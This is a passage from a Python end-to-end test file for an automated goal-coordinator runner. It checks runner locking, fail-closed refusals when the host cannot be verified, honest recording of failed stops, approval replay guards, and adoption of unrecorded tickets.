            self.assertFalse(result["acted"])
            self.assertTrue(result["detail"].get("waiting"), result)
            self.assertEqual(result["reason"], None)
        document = scenario.ledger.read()
        self.assertEqual(document["state"], states.RUNNING)
        self.assertNotIn("failures", document["counters"])
        self.assertNotIn("retries", document["counters"])
        host = scenario.world.host
        self.assertFalse(host.paused, "the host must stay armed while the runner waits")
        # The worker delivers; the same unattended run then completes the ticket.
        scenario.work_ticket("c1-temp-convert", files=T1_FILES, message="feat: toFahrenheit")
        scenario.approve_review("c1-temp-convert")
        accepted = scenario.tick()
        self.assertEqual(accepted["state"], states.TICKET_ACCEPTED, accepted)

    def test_a_live_foreign_runner_is_refused_not_killed(self):
        """E2E (F2): a second runner sees a live pid holding no lock and refuses with
        RUNNER_BUSY; it must NOT record RUNNER_DIED against a healthy goal."""
        scenario = self.scenario("spurious-guard")
        scenario.init()
        scenario.authorize()
        scenario.sign_next()
        scenario.start_loop()
        self.assertEqual(scenario.tick()["state"], states.RUNNING)
        child = os.fork()
        if child == 0:  # pragma: no cover - the forked child
            try:
                runner = scenario.runner()
                runner.begin()
                time.sleep(30)
            finally:
                os._exit(0)
        time.sleep(0.6)
        try:
            refused = scenario.tick()
            self.assertEqual(refused["state"], states.RUNNING, refused)
            self.assertEqual(refused["reason"], states.R_RUNNER_BUSY, refused)
            self.assertNotIn("runner_died", scenario.event_kinds())
            document = scenario.ledger.read()
            self.assertEqual(document["state"], states.RUNNING)
        finally:
            os.kill(child, signal.SIGKILL)
            os.waitpid(child, 0)
        # Once the previous runner is actually dead, the next start detects it.
        killed = scenario.tick()
        self.assertEqual(killed["state"], states.STOP_FAILED, killed)
        self.assertEqual(killed["reason"], states.R_RUNNER_DIED, killed)
        self.assertIn("runner_died", scenario.event_kinds())

    def test_an_unverifiable_host_refuses_to_advance(self):
        """E2E (F2): if the host cannot be read, the runner refuses (fail-closed)
        instead of guessing that the host is disarmed."""
        scenario = self.scenario("host-unverified")
        scenario.init()
        scenario.authorize()
        scenario.sign_next()
        scenario.start_loop()
        self.assertEqual(scenario.tick()["state"], states.RUNNING)
        scenario.world.host.outage = True
        try:
            result = scenario.tick()
            self.assertEqual(result["state"], states.RUNNING, result)
            self.assertEqual(result["reason"], states.R_HOST_UNVERIFIED, result)
            self.assertFalse(result["acted"])
        finally:
            scenario.world.host.outage = False
        document = scenario.ledger.read()
        self.assertEqual(document["state"], states.RUNNING)
        self.assertEqual(harness.execution_state(document, "c1-temp-convert"), "DISPATCHED")

    def test_a_deadline_pause_whose_disarm_fails_records_stop_failed(self):
        """E2E (F2): a pause that cannot be verified is never a quiet PAUSED — the
        verified stop sequence runs and records STOP_FAILED honestly."""
        from datetime import timedelta

        from goal_coordinator.util import parse_iso
        scenario = self.scenario("deadline-disarm")
        scenario.init()
        scenario.authorize()
        scenario.sign_next()
        scenario.start_loop()
        self.assertEqual(scenario.tick()["state"], states.RUNNING)
        base = parse_iso(scenario.ledger.read()["created_at"])
        clock = lambda: (base + timedelta(minutes=50)).isoformat()  # noqa: E731
        runner = Runner(scenario.ledger, scenario.governance(), scenario.world.github,
                        scenario.world.base(), dispatch_timeout_seconds=5,
                        tick_seconds=0.05, clock=clock)
        scenario.world.host.fail_disable = True
        try:
            result = runner.tick().as_dict()
        finally:
            scenario.world.host.fail_disable = False
        self.assertEqual(result["state"], states.STOP_FAILED, result)
        # The surfaced reason is the failed stop; the original cause and the failed
        # disarm are both preserved in the verified stop's facts.
        self.assertEqual(result["reason"], states.R_STOP_FAILED, result)
        self.assertEqual(result["detail"]["facts"]["reason"], states.R_TICKET_DEADLINE, result)
        self.assertIn("disarm_unverified", json.dumps(result))
        document = scenario.ledger.read()
        self.assertEqual(document["state"], states.STOP_FAILED)
        self.assertEqual((document.get("stop") or {}).get("reason"), states.R_TICKET_DEADLINE)
        self.assertNotEqual(document["state"], states.PAUSED)

    def test_an_approval_file_marker_cannot_bypass_the_store_replay_check(self):
        """E2E (F4): two independent refusals, each for its own reason.

        M1-T1 made the consumer the Vendor's: a file carrying an unknown key no longer
        reaches the Store at all — ``ApprovalSchema`` is strict, so the marker is refused
        as an invalid record. The Store replay guard is then proven on its own with the
        unmarked file, which *does* validate and is still refused as a replay.
        """
        scenario = self.scenario("replay-marker")
        scenario.init()
        scenario.authorize()
        # authorize() already signs T1 (harness.authorize calls sign_next). Calling
        # sign_next() again re-signs the same ticket — T1's status stays PLANNED until
        # the host arms it — producing a SECOND approval file for the same issue.
        # arm() matches the approval by issue and reads the sorted-first file, while
        # the Store seed below uses whatever file the glob picked; when the two files
        # disagree the replay check is missed. One approval file keeps this exact.
        document = scenario.ledger.read()
        key = document["order"][0]
        approvals_dir = Path(scenario.ledger.paths.approvals_dir)
        target_issue = int(document["tickets"][key]["issue"])
        approval_path = next(
            p for p in approvals_dir.glob("approval-*.json")
            if json.loads(p.read_text()).get("issue") == target_issue)
        approval = json.loads(approval_path.read_text())
        scenario.world.operator_store.kv[f"local-operator-approval:{approval['id']}"] = {
            "status": "accepted", "issue": approval["issue"], "at": now_iso()}
        governance = scenario.governance()
        # M1-T1: ``verify_approval`` now runs the Vendor's own ``ApprovalSchema``, which is
        # strict, so an unknown key in the file is refused before the Store is consulted.
        # That is a stronger version of the same property — the marker still cannot bypass
        # the replay guard — and the unmarked run below keeps the replay claim itself.
        approval["_verified"] = True
        approval_path.write_text(json.dumps(approval))
        with self.assertRaises(GovernanceError) as marked:
            governance.arm(document, key=key, snapshot=document["settings"]["snapshot"])
        # The strict schema refuses the unknown key before any Store lookup.
        self.assertEqual(marked.exception.reason, states.R_APPROVAL_INVALID)
        self.assertIn("invalid_record", str(marked.exception))
        approval.pop("_verified", None)
        approval_path.write_text(json.dumps(approval))
        with self.assertRaises(GovernanceError) as caught:
            governance.arm(document, key=key, snapshot=document["settings"]["snapshot"])
        self.assertEqual(caught.exception.reason, states.R_REPLAY_APPROVAL)

    def test_the_store_kv_issue_replay_guard_refuses_preflight(self):
        """E2E (F4): the coordinator-side replay guard — an operator-supplied Store
        export that already authorises the Issue refuses a second authorization."""
        import dataclasses

        scenario = self.scenario("replay-kv")
        scenario.init()
        scenario.authorize()
        document = scenario.ledger.read()
        key = document["order"][0]
        governance = scenario.governance()
        # trust.issue_authorised looks up the KV under the PREFIXED key
        # local-operator-issue:<repo>#<n> (trust.py), so the seeded export must use
        # the same convention.
        issue_key = f"local-operator-issue:{document['goal']['repository']}#{document['tickets'][key]['issue']}"
        governance.trust = dataclasses.replace(
            governance.trust, _extra_kv={issue_key: {"approvalId": "earlier"}})
        with self.assertRaises(GovernanceError) as caught:
            governance.preflight(document, key=key, snapshot=document["settings"]["snapshot"])
        self.assertEqual(caught.exception.reason, states.R_REPLAY_APPROVAL)

    def test_stop_adopts_a_late_ticket_and_verifies_it(self):
        """E2E (F2): a Ticket that exists while the ledger has none is not ignored.

        The third pilot's shape: the host was armed and the approval consumed, but the
        ledger never recorded a Ticket id. M2's stop derives the goal's tickets from the
        Host by Issue number, so such a Ticket is adopted (``late_ticket``) and its
        ended/quiet state is verified like any other — and a Ticket that still names a
        live worker refuses a clean STOPPED.
        """
        scenario = self.scenario("late-ticket")
        scenario.init()
        scenario.authorize()
        scenario.start_loop()
        host = scenario.world.host
        host.fail_quiet = True

        # The Host created the Ticket during the dispatch, but the ledger never got the
        # observation (the third pilot's DISPATCHED-with-null-ticket_id shape).
        scenario.tick()
        self.assertEqual(len(host.tickets), 1, "the Host created the Ticket")

        def unobserved(document):
            entry = document["tickets"]["c1-temp-convert"]
            entry["ticket_id"] = None
            entry["ticket_short_name"] = None
            entry["branch"] = None
        scenario.ledger.update(unobserved, kind="test_unobserved_ticket")
        document = scenario.ledger.read()
        self.assertIsNone(document["tickets"]["c1-temp-convert"].get("ticket_id"),
                          "the ledger holds no ticket id")

        stopped = G.stop(runtime=scenario.world.runtime, goal_id=scenario.goal_id,
                         reason="human stop with an unobserved Ticket",
                         governance=scenario.governance(), wait_seconds=3)
        facts = stopped["facts"]
        self.assertEqual(stopped["state"], states.STOP_FAILED, stopped)
        self.assertIn("late_ticket", json.dumps(facts), facts)
        self.assertIn("no_live_worker", json.dumps(facts["blocking"]), facts)


if __name__ == "__main__":
    unittest.main()
